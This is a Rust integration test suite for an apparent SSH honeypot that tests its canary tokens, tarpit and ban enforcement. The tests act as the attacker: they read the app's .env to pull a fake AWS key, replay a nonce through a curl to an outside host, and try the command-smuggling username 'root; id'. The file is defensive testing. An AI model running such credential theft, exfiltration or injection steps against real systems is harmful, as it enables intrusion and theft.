mod machine;

use std::borrow::Cow;
use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::path::PathBuf;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use haldir_core::{
    ActorKey, CanaryEngine, CanaryId, CanaryKind, Company, EnforcementAction, EnforcementCommand,
    HaldirConfig, KeyRing, RegisteredCanary,
};
use haldir_enforce::{BanTable, BanVerdict};
use haldir_ssh::{HaldirSshServer, SshDeps, SshServerConfig};
use haldir_storage::SqliteStore;
use machine::{app_folder, aws_key_id, note};
use russh::keys::{Algorithm, HashAlg, PrivateKey, PrivateKeyWithHashAlg, PublicKeyOrCertificate};
use russh::{ChannelMsg, Disconnect, Names, Preferred, client, kex};
use tempfile::TempDir;
use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};
use tokio::net::TcpStream;
use tokio::sync::watch;

const NODE_SECRET: [u8; 32] = [0x7A; 32];

struct TestClient {
    negotiated_kex: Arc<Mutex<Option<String>>>,
}

impl TestClient {
    fn new() -> (Self, Arc<Mutex<Option<String>>>) {
        let negotiated_kex = Arc::new(Mutex::new(None));
        (
            Self {
                negotiated_kex: Arc::clone(&negotiated_kex),
            },
            negotiated_kex,
        )
    }
}

impl client::Handler for TestClient {
    type Error = russh::Error;

    async fn check_server_key(
        &mut self,
        _server_public_key: &PublicKeyOrCertificate,
    ) -> Result<bool, Self::Error> {
        Ok(true)
    }

    async fn kex_done(
        &mut self,
        _shared_secret: Option<&[u8]>,
        names: &Names,
        _session: &mut client::Session,
    ) -> Result<(), Self::Error> {
        if let Ok(mut guard) = self.negotiated_kex.lock() {
            *guard = Some(names.kex.as_ref().to_owned());
        }
        Ok(())
    }
}

fn now_unix_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| u64::try_from(d.as_millis()).unwrap_or(u64::MAX))
        .unwrap_or(0)
}

fn test_policy(host_key_path: PathBuf) -> HaldirConfig {
    // The clients of these tests come from loopback, and by default a proxy is expected there.
    let mut cfg = HaldirConfig { trusted_proxies: Vec::new(), ..HaldirConfig::default() };
    cfg.ssh.listen_addr = "127.0.0.1:0".to_owned();
    cfg.ssh.host_key_path = host_key_path.to_string_lossy().into_owned();
    cfg.ssh.reject_first_n_auth_attempts = 1;
    cfg.ssh.ssh_tarpit_permits = 2;
    cfg.ssh.max_session_duration_secs = 30;
    cfg
}

fn test_canary_engine(extra: Vec<RegisteredCanary>) -> CanaryEngine {
    let secret = [0x42u8; 32];
    let mut engine = CanaryEngine::new(KeyRing::new(1, secret, vec![]), extra);
    engine.set_aws_account(Company::of(&NODE_SECRET).account);
    engine
}

struct TestHarness {
    _dir: TempDir,
    addr: SocketAddr,
    host_key_path: PathBuf,
    ban_table: Arc<BanTable>,
    store: SqliteStore,
    shutdown_tx: watch::Sender<bool>,
    task: tokio::task::JoinHandle<Result<(), haldir_ssh::SshError>>,
}

impl TestHarness {
    fn start(cfg: SshServerConfig, extra_canaries: Vec<RegisteredCanary>) -> Self {
        Self::start_with_busy_timeout(cfg, extra_canaries, 5_000)
    }

    fn start_with_busy_timeout(
        mut cfg: SshServerConfig,
        extra_canaries: Vec<RegisteredCanary>,
        busy_timeout_ms: u64,
    ) -> Self {
        let dir = tempfile::tempdir().expect("tempdir");
        let db_path = dir.path().join("haldir.db");
        let host_key_path = dir.path().join("ssh_host_ed25519_key");
        cfg.policy.ssh.host_key_path = host_key_path.to_string_lossy().into_owned();
        let store =
            SqliteStore::open_with_busy_timeout(&db_path, busy_timeout_ms).expect("open sqlite");
        let ban_table = Arc::new(BanTable::new(cfg.policy.allowlist_cidrs.clone()));
        let canary_engine = Arc::new(test_canary_engine(extra_canaries));
        let deps = SshDeps {
            ban_table: Arc::clone(&ban_table),
            canary_engine,
            store: Some(store.clone()),
            llm: None,
            node_secret: [0x7Au8; 32],
        };
        let server = HaldirSshServer::bind(cfg, deps).expect("bind ssh server");
        let addr = server.local_addr();
        let (shutdown_tx, shutdown_rx) = watch::channel(false);
        let task = tokio::spawn(server.serve(shutdown_rx));
        Self {
            _dir: dir,
            addr,
            host_key_path,
            ban_table,
            store,
            shutdown_tx,
            task,
        }
    }

    async fn stop(self) {
        let _ = self.shutdown_tx.send(true);
        let res = tokio::time::timeout(Duration::from_secs(5), self.task)
            .await
            .expect("server shutdown timeout")
            .expect("server task join");
        res.expect("server exited cleanly");
    }
}

fn client_config_with_kex(kex_list: &'static [kex::Name]) -> Arc<client::Config> {
    Arc::new(client::Config {
        preferred: Preferred {
            kex: Cow::Borrowed(kex_list),
            ..Preferred::default()
        },
        ..client::Config::default()
    })
}

async fn exec_command(
    session: &mut client::Handle<TestClient>,
    cmd: &str,
) -> (String, String, Option<u32>) {
    let mut channel = session.channel_open_session().await.expect("open channel");
    channel.exec(true, cmd.as_bytes()).await.expect("exec");
    let mut stdout = Vec::new();
    let mut stderr = Vec::new();
    let mut exit_status = None;
    while let Some(msg) = channel.wait().await {
        match msg {
            ChannelMsg::Data { data } => stdout.extend_from_slice(&data),
            ChannelMsg::ExtendedData { data, ext: 1 } => stderr.extend_from_slice(&data),
            ChannelMsg::ExitStatus { exit_status: code } => exit_status = Some(code),
            ChannelMsg::Close => break,
            _ => {}
        }
    }
    (
        String::from_utf8_lossy(&stdout).into_owned(),
        String::from_utf8_lossy(&stderr).into_owned(),
        exit_status,
    )
}

fn build_proxy_v2_ipv4(src_ip: Ipv4Addr) -> Vec<u8> {
    let mut pkt = vec![
        0x0D, 0x0A, 0x0D, 0x0A, 0x00, 0x0D, 0x0A, 0x51, 0x55, 0x49, 0x54, 0x0A, 0x21, 0x11, 0x00,
        0x0C,
    ];
    pkt.extend_from_slice(&src_ip.octets());
    pkt.extend_from_slice(&[127, 0, 0, 1]);
    pkt.extend_from_slice(&50000u16.to_be_bytes());
    pkt.extend_from_slice(&2222u16.to_be_bytes());
    pkt
}

#[tokio::test]
async fn test_real_ssh_auth_realism_and_vfs_persistence() {
    let mut cfg = SshServerConfig::new(test_policy(PathBuf::from("unused")));
    cfg.policy.ssh.accepted_credentials =
        vec!["root:hunter2".to_owned(), "deploy:anything".to_owned()];
    cfg.auth_rejection_delay = Duration::from_millis(20);
    let harness = TestHarness::start(cfg, vec![]);

    // Host key persisted with 0600 permissions on Unix.
    let key_bytes_first = std::fs::read(&harness.host_key_path).expect("read host key");
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = std::fs::metadata(&harness.host_key_path)
            .expect("host key metadata")
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(mode, 0o600, "host key must be mode 0600");
    }

    // Re-binding against the same host key path reuses the persisted Ed25519 key.
    let mut cfg_reuse = SshServerConfig::new(test_policy(harness.host_key_path.clone()));
    cfg_reuse.policy.ssh.listen_addr = "127.0.0.1:0".to_owned();
    let reused = HaldirSshServer::bind(
        cfg_reuse,
        SshDeps {
            ban_table: Arc::new(BanTable::new(vec![])),
            canary_engine: Arc::new(test_canary_engine(vec![])),
            store: None,
            llm: None,
            node_secret: [0x7Au8; 32],
        },
    )
    .expect("rebind with persisted host key");
    drop(reused);
    assert_eq!(
        std::fs::read(&harness.host_key_path).expect("read host key after rebind"),
        key_bytes_first
    );

    // First session: the hybrid KEX of OpenSSH 9.6, first password rejected, second succeeds.
    let (handler1, kex1) = TestClient::new();
    let client_cfg = client_config_with_kex(&[
        kex::MLKEM768X25519_SHA256,
        kex::SNTRUP761X25519_SHA512_OPENSSH,
        kex::CURVE25519,
    ]);
    let mut session1 = client::connect(client_cfg.clone(), harness.addr, handler1)
        .await
        .expect("connect session1");
    assert_eq!(
        kex1.lock().expect("kex lock").as_deref(),
        Some("sntrup761x25519-sha512@openssh.com")
    );

    let first_auth = session1
        .authenticate_password("root", "wrongpass")
        .await
        .expect("first password attempt");
    assert!(!first_auth.success(), "first attempt must be rejected");

    let second_auth = session1
        .authenticate_password("root", "hunter2")
        .await
        .expect("second password attempt");
    assert!(second_auth.success(), "second attempt must succeed");

    let (stdout, stderr, code) = exec_command(
        &mut session1,
        "mkdir /tmp/loot && echo pwned > /tmp/loot/flag && cat /tmp/loot/flag",
    )
    .await;
    assert_eq!(code, Some(0), "stderr={stderr}");
    assert_eq!(stdout, "pwned\n");

    // Interactive PTY shell line buffer + backspace + exit.
    let mut shell = session1.channel_open_session().await.expect("open pty ch");
    shell
        .request_pty(true, "xterm-256color", 80, 24, 0, 0, &[])
        .await
        .expect("pty req");
    shell.request_shell(true).await.expect("shell req");
    shell
        .data(&b"ecX\x7fho pty-ok\r"[..])
        .await
        .expect("send pty cmd");
    shell.data(&b"exit\r"[..]).await.expect("send exit");
    let mut pty_out = Vec::new();
    while let Some(msg) = shell.wait().await {
        match msg {
            ChannelMsg::Data { data } => pty_out.extend_from_slice(&data),
            ChannelMsg::Close => break,
            _ => {}
        }
    }
    let pty_text = String::from_utf8_lossy(&pty_out);
    assert!(
        pty_text.contains("pty-ok"),
        "expected interactive PTY output, got: {pty_text:?}"
    );
    let _ = session1
        .disconnect(Disconnect::ByApplication, "", "")
        .await;

    // Second session from same actor: SNTRUP761 PQ KEX works and VFS overlay persisted in SQLite.
    let (handler2, kex2) = TestClient::new();
    let sntrup_cfg = client_config_with_kex(&[kex::SNTRUP761X25519_SHA512_OPENSSH]);
    let mut session2 = client::connect(sntrup_cfg, harness.addr, handler2)
        .await
        .expect("connect session2");
    assert_eq!(
        kex2.lock().expect("kex lock").as_deref(),
        Some("sntrup761x25519-sha512@openssh.com")
    );
    assert!(
        session2
            .authenticate_password("deploy", "anything")
            .await
            .expect("reconnect auth")
            .success()
    );
    let (stdout2, stderr2, code2) = exec_command(&mut session2, "cat /tmp/loot/flag").await;
    assert_eq!(code2, Some(0), "stderr2={stderr2}");
    assert_eq!(stdout2, "pwned\n");
    let _ = session2
        .disconnect(Disconnect::ByApplication, "", "")
        .await;

    let overlay = harness
        .store
        .load_vfs_overlay_async("ssh:127.0.0.1")
        .await
        .expect("load overlay");
    assert!(!overlay.is_empty(), "expected persisted SQLite vfs_overlays");
    let counts_before = harness.store.count_rows_async().await.expect("counts before prune");
    assert!(counts_before.actors >= 1, "expected persisted actor row");
    assert!(counts_before.sessions >= 1, "expected persisted session row");
    assert!(counts_before.vfs_overlays >= 1, "expected persisted overlay row");

    let prune_stats = harness
        .store
        .prune_expired_async(now_unix_ms() + 2 * 86_400_000)
        .await
        .expect("prune expired");
    assert!(prune_stats.sessions_deleted >= 1);
    assert!(prune_stats.vfs_overlays_deleted >= 1);
    let counts_after = harness.store.count_rows_async().await.expect("counts after prune");
    assert_eq!(counts_after.sessions, 0);
    assert_eq!(counts_after.vfs_overlays, 0);

    harness.stop().await;
}

#[tokio::test]
async fn test_real_ssh_pubkey_canary_and_env_read_triggers_enforcement() {
    let client_key =
        PrivateKey::random(&mut russh::keys::key::safe_rng(), Algorithm::Ed25519).expect("keygen");
    let fp = client_key.public_key().fingerprint(HashAlg::Sha256).to_string();
    let pubkey_canary = RegisteredCanary {
        id: CanaryId([0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88]),
        kind: CanaryKind::SshPubKey,
        token: fp,
        secret: None,
        scope: "ssh:pubkey".to_owned(),
        revoked: false,
        created_at_ms: now_unix_ms(),
    };

    // Part A: SSH pubkey canary triggers BanTable::Drop + SQLite outbox row.
    let mut cfg_a = SshServerConfig::new(test_policy(PathBuf::from("unused")));
    cfg_a.auth_rejection_delay = Duration::from_millis(10);
    let harness_a = TestHarness::start(cfg_a, vec![pubkey_canary]);
    let (handler_a, _) = TestClient::new();
    let mut session_a = client::connect(
        client_config_with_kex(&[kex::SNTRUP761X25519_SHA512_OPENSSH]),
        harness_a.addr,
        handler_a,
    )
    .await
    .expect("connect pubkey canary");
    let auth_a = session_a
        .authenticate_publickey("deploy", PrivateKeyWithHashAlg::new(Arc::new(client_key), None))
        .await
        .expect("pubkey auth");
    assert!(auth_a.success(), "pubkey canary auth accepted for observation");
    assert_eq!(
        harness_a
            .ban_table
            .check(&ActorKey::Ip(IpAddr::V4(Ipv4Addr::LOCALHOST)), None, now_unix_ms()),
        BanVerdict::Drop
    );
    let counts_a = harness_a.store.count_rows_async().await.expect("counts A");
    assert_eq!(counts_a.canary_trips, 1);
    assert!(counts_a.outbox_pending >= 1);
    let _ = session_a.disconnect(Disconnect::ByApplication, "", "").await;
    harness_a.stop().await;

    // Part B: Reading the .env of the app and replaying its AKIA canary triggers Drop + outbox row.
    let mut cfg_b = SshServerConfig::new(test_policy(PathBuf::from("unused")));
    cfg_b.policy.ssh.reject_first_n_auth_attempts = 0;
    cfg_b.policy.ssh.accepted_credentials = vec!["deploy:pw".to_owned()];
    cfg_b.auth_rejection_delay = Duration::from_millis(10);
    let harness_b = TestHarness::start(cfg_b, vec![]);
    let (handler_b, _) = TestClient::new();
    let mut session_b = client::connect(
        client_config_with_kex(&[kex::SNTRUP761X25519_SHA512_OPENSSH]),
        harness_b.addr,
        handler_b,
    )
    .await
    .expect("connect env canary");
    assert!(
        session_b
            .authenticate_password("deploy", "pw")
            .await
            .expect("auth B")
            .success()
    );
    let app = app_folder(&exec_command(&mut session_b, "ps aux").await.0);
    let akia_token = aws_key_id(&exec_command(&mut session_b, &format!("cat {app}/.env")).await.0);
    assert!(akia_token.starts_with("AKIA"), "got token: {akia_token}");

    let _ = exec_command(&mut session_b, &format!("echo {akia_token}")).await;
    assert_eq!(
        harness_b
            .ban_table
            .check(&ActorKey::Ip(IpAddr::V4(Ipv4Addr::LOCALHOST)), None, now_unix_ms()),
        BanVerdict::Drop
    );
    let counts_b = harness_b.store.count_rows_async().await.expect("counts B");
    assert_eq!(counts_b.canary_trips, 2, "the file was read, then the key was used");
    assert!(counts_b.outbox_pending >= 1);
    let _ = session_b.disconnect(Disconnect::ByApplication, "", "").await;
    harness_b.stop().await;

    // Part C: Reading the README.md of the app and replaying its semantic nonce triggers Tarpit + outbox.
    let mut cfg_c = SshServerConfig::new(test_policy(PathBuf::from("unused")));
    cfg_c.policy.ssh.reject_first_n_auth_attempts = 0;
    cfg_c.policy.ssh.accepted_credentials = vec!["deploy:pw".to_owned()];
    cfg_c.auth_rejection_delay = Duration::from_millis(10);
    let harness_c = TestHarness::start(cfg_c, vec![]);
    let (handler_c, _) = TestClient::new();
    let mut session_c = client::connect(
        client_config_with_kex(&[kex::SNTRUP761X25519_SHA512_OPENSSH]),
        harness_c.addr,
        handler_c,
    )
    .await
    .expect("connect semantic canary");
    assert!(
        session_c
            .authenticate_password("deploy", "pw")
            .await
            .expect("auth C")
            .success()
    );
    let app = app_folder(&exec_command(&mut session_c, "ps aux").await.0);
    let nonce = note(&exec_command(&mut session_c, &format!("cat {app}/README.md")).await.0);
    let _ = exec_command(&mut session_c, &format!("curl http://example/{nonce}")).await;
    assert_eq!(
        harness_c
            .ban_table
            .check(&ActorKey::Ip(IpAddr::V4(Ipv4Addr::LOCALHOST)), None, now_unix_ms()),
        BanVerdict::Tarpit
    );
    let counts_c = harness_c.store.count_rows_async().await.expect("counts C");
    assert_eq!(counts_c.canary_trips, 2, "the note was read, then it was repeated");
    assert!(counts_c.outbox_pending >= 1);
    let _ = session_c.disconnect(Disconnect::ByApplication, "", "").await;
    harness_c.stop().await;

    // Part D: Unknown non-canary pubkey respects reject_first_n = 1 when explicitly enabled.
    let unknown_key =
        PrivateKey::random(&mut russh::keys::key::safe_rng(), Algorithm::Ed25519).expect("keygen");
    let unknown_key = Arc::new(unknown_key);
    let mut cfg_d = SshServerConfig::new(test_policy(PathBuf::from("unused")));
    cfg_d.policy.ssh.reject_first_n_auth_attempts = 1;
    cfg_d.policy.ssh.allow_any_publickey = true;
    cfg_d.auth_rejection_delay = Duration::from_millis(10);
    let harness_d = TestHarness::start(cfg_d, vec![]);
    let (handler_d, _) = TestClient::new();
    let mut session_d = client::connect(
        client_config_with_kex(&[kex::SNTRUP761X25519_SHA512_OPENSSH]),
        harness_d.addr,
        handler_d,
    )
    .await
    .expect("connect unknown pubkey");
    let first_pk = session_d
        .authenticate_publickey(
            "deploy",
            PrivateKeyWithHashAlg::new(Arc::clone(&unknown_key), None),
        )
        .await
        .expect("first unknown pk");
    assert!(!first_pk.success(), "first unknown pubkey must be rejected");
    let second_pk = session_d
        .authenticate_publickey("deploy", PrivateKeyWithHashAlg::new(unknown_key, None))
        .await
        .expect("second unknown pk");
    assert!(second_pk.success(), "second unknown pubkey must succeed");
    assert_eq!(
        harness_d
            .ban_table
            .check(&ActorKey::Ip(IpAddr::V4(Ipv4Addr::LOCALHOST)), None, now_unix_ms()),
        BanVerdict::Allow
    );
    let _ = session_d.disconnect(Disconnect::ByApplication, "", "").await;
    harness_d.stop().await;
}

/// A `VACUUM` may hold the write lock longer than the store waits for it.
#[tokio::test]
async fn test_ban_is_saved_after_the_database_was_locked() {
    let key =
        PrivateKey::random(&mut russh::keys::key::safe_rng(), Algorithm::Ed25519).expect("keygen");
    let canary = RegisteredCanary {
        id: CanaryId([0x21; 8]),
        kind: CanaryKind::SshPubKey,
        token: key.public_key().fingerprint(HashAlg::Sha256).to_string(),
        secret: None,
        scope: "ssh:pubkey".to_owned(),
        revoked: false,
        created_at_ms: now_unix_ms(),
    };
    let mut cfg = SshServerConfig::new(test_policy(PathBuf::from("unused")));
    cfg.auth_rejection_delay = Duration::from_millis(10);
    let harness = TestHarness::start_with_busy_timeout(cfg, vec![canary], 100);
    let (handler, _) = TestClient::new();
    let mut session = client::connect(
        client_config_with_kex(&[kex::SNTRUP761X25519_SHA512_OPENSSH]), harness.addr, handler,
    )
    .await
    .expect("connect");
    let lock =
        rusqlite::Connection::open(harness._dir.path().join("haldir.db")).expect("second connection");
    lock.execute_batch("BEGIN IMMEDIATE").expect("lock");
    let login = tokio::spawn(async move {
        let _ = session
            .authenticate_publickey("deploy", PrivateKeyWithHashAlg::new(Arc::new(key), None))
            .await;
    });
    tokio::time::sleep(Duration::from_millis(1_500)).await;
    assert_eq!(
        harness.ban_table.check(&ActorKey::Ip(IpAddr::V4(Ipv4Addr::LOCALHOST)), None, now_unix_ms()),
        BanVerdict::Drop
    );
    lock.execute_batch("COMMIT").expect("unlock");

    let mut saved = 0;
    for _ in 0..200 {
        saved = harness.store.count_rows_async().await.expect("counts").canary_trips;
        if saved > 0 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert_eq!(saved, 1, "the ban is gone after a restart");
    login.abort();
    harness.stop().await;
}

#[tokio::test]
async fn test_real_ssh_slow_banner_tarpit_bulkhead() {
    let mut policy = test_policy(PathBuf::from("unused"));
    policy.ssh.proxy_protocol_v2 = true;
    policy.ssh.reject_first_n_auth_attempts = 0;
    policy.ssh.ssh_tarpit_permits = 1;
    policy.ssh.accepted_credentials = vec!["deploy:pw".to_owned()];
    policy.trusted_proxies = vec!["127.0.0.0/8".parse().expect("cidr")];
    let mut cfg = SshServerConfig::new(policy);
    cfg.tarpit_interval = Duration::from_millis(120);
    cfg.tarpit_max_lines = 4;
    cfg.auth_rejection_delay = Duration::from_millis(10);

    let harness = TestHarness::start(cfg, vec![]);
    let blocked_ip = Ipv4Addr::new(203, 0, 113, 50);
    let benign_ip = Ipv4Addr::new(198, 51, 100, 10);
    harness.ban_table.apply(
        &EnforcementCommand::new(
            EnforcementAction::DropIp {
                ip: IpAddr::V4(blocked_ip),
                ttl_secs: 60,
            },
            None,
            1,
            now_unix_ms(),
            60,
        ),
        now_unix_ms(),
    );

    // First blocked scanner consumes the single tarpit permit and receives slow RFC 4253 lines.
    let mut tarpit_stream = TcpStream::connect(harness.addr).await.expect("tarpit conn 1");
    tarpit_stream
        .write_all(&build_proxy_v2_ipv4(blocked_ip))
        .await
        .expect("send proxy v2 1");
    let mut reader = BufReader::new(tarpit_stream);
    let mut first_line = String::new();
    reader
        .read_line(&mut first_line)
        .await
        .expect("read first tarpit line");
    let first_line_at = Instant::now();
    assert!(!first_line.starts_with("SSH-"), "must be pre-banner line");
    assert!(first_line.ends_with("\r\n"), "must end in CRLF: {first_line:?}");
    assert!(
        !first_line.to_ascii_lowercase().contains("haldir"),
        "tarpit wire output must contain zero product fingerprint: {first_line:?}"
    );

    // While permit #1 is held, a second blocked scanner is shed immediately.
    let shed_start = Instant::now();
    let mut tarpit_stream2 = TcpStream::connect(harness.addr).await.expect("tarpit conn 2");
    tarpit_stream2
        .write_all(&build_proxy_v2_ipv4(blocked_ip))
        .await
        .expect("send proxy v2 2");
    let mut buf = [0u8; 64];
    let n = tokio::time::timeout(Duration::from_millis(500), tarpit_stream2.read(&mut buf))
        .await
        .expect("shed must not block")
        .expect("read conn 2");
    assert_eq!(n, 0, "second blocked conn should be shed immediately");
    assert!(shed_start.elapsed() < Duration::from_millis(200));

    // Meanwhile, a non-blocked client completes a full SSH session without stalling!
    let mut normal_stream = TcpStream::connect(harness.addr).await.expect("normal conn");
    normal_stream
        .write_all(&build_proxy_v2_ipv4(benign_ip))
        .await
        .expect("send proxy v2 benign");
    let (handler, _) = TestClient::new();
    let mut session = client::connect_stream(
        client_config_with_kex(&[kex::SNTRUP761X25519_SHA512_OPENSSH]),
        normal_stream,
        handler,
    )
    .await
    .expect("normal ssh handshake must succeed despite full tarpit bulkhead");
    assert!(
        session
            .authenticate_password("deploy", "pw")
            .await
            .expect("normal auth")
            .success()
    );
    let (out, _, code) = exec_command(&mut session, "whoami").await;
    assert_eq!(code, Some(0));
    assert_eq!(out, "deploy\n");
    let _ = session.disconnect(Disconnect::ByApplication, "", "").await;

    // Verify first blocked scanner kept receiving valid slow pre-banner drip lines.
    let mut second_line = String::new();
    reader
        .read_line(&mut second_line)
        .await
        .expect("read second tarpit line");
    assert!(
        first_line_at.elapsed() >= Duration::from_millis(80),
        "tarpit must pace lines slowly (elapsed {:?})",
        first_line_at.elapsed()
    );
    assert!(!second_line.starts_with("SSH-"));
    assert!(second_line.ends_with("\r\n"));
    assert!(
        !second_line.to_ascii_lowercase().contains("haldir"),
        "tarpit wire output must contain zero product fingerprint: {second_line:?}"
    );

    harness.stop().await;
}

#[tokio::test]
async fn test_real_ssh_username_persona_root_and_custom_user() {
    let canary_key =
        PrivateKey::random(&mut russh::keys::key::safe_rng(), Algorithm::Ed25519).expect("keygen");
    let canary_fp = canary_key.public_key().fingerprint(HashAlg::Sha256).to_string();
    let pubkey_canary = RegisteredCanary {
        id: CanaryId([0xAA, 0xBB, 0xCC, 0xDD, 0x11, 0x22, 0x33, 0x44]),
        kind: CanaryKind::SshPubKey,
        token: canary_fp,
        secret: None,
        scope: "ssh:pubkey".to_owned(),
        revoked: false,
        created_at_ms: now_unix_ms(),
    };
    let mut cfg = SshServerConfig::new(test_policy(PathBuf::from("unused")));
    cfg.policy.ssh.reject_first_n_auth_attempts = 0;
    cfg.policy.ssh.accepted_credentials =
        vec!["root:toor".to_owned(), "ops-admin.1:secret".to_owned()];
    cfg.auth_rejection_delay = Duration::from_millis(10);
    let harness = TestHarness::start(cfg, vec![pubkey_canary]);
    let kex_cfg = client_config_with_kex(&[kex::SNTRUP761X25519_SHA512_OPENSSH]);

    // 1. Logging in as root yields uid=0(root), /root home, and `# ` prompt.
    let (h_root, _) = TestClient::new();
    let mut root_sess = client::connect(kex_cfg.clone(), harness.addr, h_root)
        .await
        .expect("connect root");
    assert!(
        root_sess
            .authenticate_password("root", "toor")
            .await
            .expect("auth root")
            .success()
    );
    let (who_root, _, code_who) = exec_command(&mut root_sess, "whoami").await;
    assert_eq!(code_who, Some(0));
    assert_eq!(who_root, "root\n");
    let (id_root, _, code_id) = exec_command(&mut root_sess, "id").await;
    assert_eq!(code_id, Some(0));
    assert_eq!(id_root, "uid=0(root) gid=0(root) groups=0(root)\n");
    let (pwd_root, _, code_pwd) = exec_command(&mut root_sess, "pwd").await;
    assert_eq!(code_pwd, Some(0));
    assert_eq!(pwd_root, "/root\n");

    let mut root_pty = root_sess.channel_open_session().await.expect("open root pty");
    root_pty
        .request_pty(true, "xterm-256color", 80, 24, 0, 0, &[])
        .await
        .expect("root pty req");
    root_pty.request_shell(true).await.expect("root shell req");
    root_pty.data(&b"exit\r"[..]).await.expect("root exit");
    let mut root_pty_out = Vec::new();
    while let Some(msg) = root_pty.wait().await {
        match msg {
            ChannelMsg::Data { data } => root_pty_out.extend_from_slice(&data),
            ChannelMsg::Close => break,
            _ => {}
        }
    }
    let root_pty_text = String::from_utf8_lossy(&root_pty_out);
    let name = Company::of(&NODE_SECRET).app.name;
    assert!(
        root_pty_text.contains(&format!("root@{name}:~# ")),
        "expected root prompt, got: {root_pty_text:?}"
    );
    let _ = root_sess
        .disconnect(Disconnect::ByApplication, "", "")
        .await;

    // 2. Logging in as a custom valid user mirrors that username in prompt, whoami, and id.
    let (h_custom, _) = TestClient::new();
    let mut custom_sess = client::connect(kex_cfg.clone(), harness.addr, h_custom)
        .await
        .expect("connect custom");
    assert!(
        custom_sess
            .authenticate_password("ops-admin.1", "secret")
            .await
            .expect("auth custom")
            .success()
    );
    let (who_custom, _, _) = exec_command(&mut custom_sess, "whoami").await;
    assert_eq!(who_custom, "ops-admin.1\n");
    let (id_custom, _, _) = exec_command(&mut custom_sess, "id").await;
    assert_eq!(
        id_custom,
        "uid=1000(ops-admin.1) gid=1000(ops-admin.1) groups=1000(ops-admin.1),4(adm),27(sudo)\n"
    );

    let mut custom_pty = custom_sess
        .channel_open_session()
        .await
        .expect("open custom pty");
    custom_pty
        .request_pty(true, "xterm-256color", 80, 24, 0, 0, &[])
        .await
        .expect("custom pty req");
    custom_pty
        .request_shell(true)
        .await
        .expect("custom shell req");
    custom_pty.data(&b"exit\r"[..]).await.expect("custom exit");
    let mut custom_pty_out = Vec::new();
    while let Some(msg) = custom_pty.wait().await {
        match msg {
            ChannelMsg::Data { data } => custom_pty_out.extend_from_slice(&data),
            ChannelMsg::Close => break,
            _ => {}
        }
    }
    let custom_pty_text = String::from_utf8_lossy(&custom_pty_out);
    assert!(
        custom_pty_text.contains(&format!("ops-admin.1@{name}:~$ ")),
        "expected custom user prompt, got: {custom_pty_text:?}"
    );
    let _ = custom_sess
        .disconnect(Disconnect::ByApplication, "", "")
        .await;

    // 3. Invalid characters in SSH username are rejected for password auth (HoneypotBuster
    //    defense), and when accepted via a canary pubkey get the account that is not root.
    let (h_bad, _) = TestClient::new();
    let mut bad_sess = client::connect(kex_cfg, harness.addr, h_bad)
        .await
        .expect("connect bad user");
    assert!(
        !bad_sess
            .authenticate_password("root; id", "pw")
            .await
            .expect("auth bad user password")
            .success(),
        "invalid username with semicolon must be rejected for password auth"
    );
    assert!(
        bad_sess
            .authenticate_publickey(
                "root; id",
                PrivateKeyWithHashAlg::new(Arc::new(canary_key), None),
            )
            .await
            .expect("auth bad user canary pubkey")
            .success(),
        "canary pubkey auth accepts for observation"
    );
    let (who_bad, _, _) = exec_command(&mut bad_sess, "whoami").await;
    assert_eq!(who_bad, "ops-admin.1\n");
    let (id_bad, _, _) = exec_command(&mut bad_sess, "id").await;
    assert_eq!(id_bad, id_custom);
    let _ = bad_sess
        .disconnect(Disconnect::ByApplication, "", "")
        .await;

    harness.stop().await;
}
